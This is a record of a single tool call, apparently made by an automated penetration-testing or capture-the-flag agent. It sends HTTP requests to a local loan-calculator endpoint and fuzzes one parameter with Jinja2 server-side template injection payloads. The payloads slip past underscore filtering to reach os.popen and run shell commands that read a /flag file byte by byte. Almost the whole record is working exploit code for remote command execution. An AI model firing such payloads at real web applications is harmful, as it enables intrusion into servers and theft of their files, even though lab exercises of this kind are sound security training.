# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg"},"max-requests":3,"query":{"payment":"100","principal":"{{params::row(v1)}}","term":"60","u":"_"},"url":"http://127.0.0.1:32859/total_loan_payments","variables":{"v1":["{%set a=request|attr('args')|attr('get')('u')%}{%set g=cycler|attr(a~a~'init'~a~a)|attr(a~a~'global'~'s'~a~a)%}{%set f=g|attr(a~a~'getit'~'em'~a~a)('os')|attr('popen')('od -An -tu1 /flag')|attr('read')()%}{%print(f|int)%}","{%set a=request|attr('args')|attr('get')('u')%}{%set g=cycler|attr(a~a~'init'~a~a)|attr(a~a~'global'~'s'~a~a)%}{%set f=g|attr(a~a~'getit'~'em'~a~a)('os')|attr('popen')('od -An -tu1 /flag|tr -s \" \" \"\\n\"|head -1|tr -d \" \"')|attr('read')()%}{%print(f|int)%}"]}},"identifier":"ssti_flag_bytes_extract"}
```

